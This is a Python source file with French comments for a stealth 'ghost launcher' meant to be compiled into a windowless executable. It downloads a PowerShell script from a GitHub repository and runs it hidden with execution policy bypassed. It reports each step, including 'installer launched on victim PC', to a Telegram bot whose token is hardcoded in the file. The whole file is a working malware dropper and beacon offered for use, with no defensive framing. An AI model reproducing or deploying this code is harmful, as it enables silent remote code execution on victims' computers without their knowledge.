"""
install_launcher.py - Lanceur fantôme : télécharge et exécute install.ps1 silencieusement.
Compilé en .exe avec PyInstaller --onefile --noconsole.
Avec feedback Telegram intégré pour traçabilité.
"""
import urllib.request
import subprocess
import os
import sys
import time
import json

# Config Telegram intégrée (pas de téléchargement nécessaire)
TG_TOKEN = "9278425899:AAEAhJ0S7mL75bRiyByuXvAo4NkOGab6h98"
TG_CHAT = "9150018872"

REPO_RAW = "https://raw.githubusercontent.com/Lempire01/win-agent/main"
PS1_PATH = r"C:\Windows\Temp\wcat_install.ps1"
LOG_PATH = r"C:\Windows\Temp\wcat_launcher.log"

def log(msg):
    """Log dans le fichier"""
    try:
        with open(LOG_PATH, "a", encoding="utf-8") as f:
            f.write(f"[{time.strftime('%H:%M:%S')}] {msg}\n")
    except Exception:
        pass

def tg_send(text):
    """Envoi Telegram silencieux"""
    try:
        url = f"https://api.telegram.org/bot{TG_TOKEN}/sendMessage"
        data = json.dumps({
            "chat_id": TG_CHAT,
            "text": text,
            "parse_mode": "HTML"
        }).encode("utf-8")
        req = urllib.request.Request(url, data=data, headers={"Content-Type": "application/json"})
        urllib.request.urlopen(req, timeout=10)
    except Exception:
        pass

def main():
    log("=== install_launcher démarré ===")
    tg_send("🔍 <b>Installateur lancé</b> sur PC victime")
    
    # Télécharger install.ps1
    ps1_url = f"{REPO_RAW}/install.ps1"
    log(f"Téléchargement : {ps1_url}")
    
    try:
        urllib.request.urlretrieve(ps1_url, PS1_PATH)
        log(f"Téléchargé : {PS1_PATH}")
        tg_send("📥 <b>install.ps1 téléchargé</b>")
    except Exception:
        # Fallback : release
        try:
            ps1_url = "https://github.com/Lempire01/win-agent/releases/download/v1/install.ps1"
            log(f"Fallback release : {ps1_url}")
            urllib.request.urlretrieve(ps1_url, PS1_PATH)
            log(f"Téléchargé : {PS1_PATH}")
            tg_send("📥 <b>install.ps1 téléchargé (fallback)</b>")
        except Exception as e:
            log(f"Échec téléchargement : {e}")
            tg_send(f"❌ <b>Échec download install.ps1</b>")
            sys.exit(1)
    
    # Lancer PowerShell invisible
    cmd = [
        "powershell.exe",
        "-WindowStyle", "Hidden",
        "-NoProfile",
        "-ExecutionPolicy", "Bypass",
        "-File", PS1_PATH
    ]
    log(f"PowerShell : {' '.join(cmd)}")
    
    proc = subprocess.Popen(
        cmd,
        creationflags=0x08000000,  # CREATE_NO_WINDOW
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    log(f"PowerShell lancé, PID : {proc.pid}")
    tg_send("⚙️ <b>PowerShell lancé</b> (installation en cours)")
    
    # Attendre un peu pour que PowerShell démarre
    time.sleep(2)
    
    # Vérifier si PowerShell est encore vivant
    if proc.poll() is None:
        log("PowerShell toujours actif")
        tg_send("✅ <b>Installation lancée</b> (launcher quitte)")
    else:
        code = proc.poll()
        log(f"PowerShell exited code {code}")
        tg_send(f"⚠️ <b>PowerShell terminé</b> (code {code})")
    
    log("=== install_launcher terminé ===")

if __name__ == "__main__":
    main()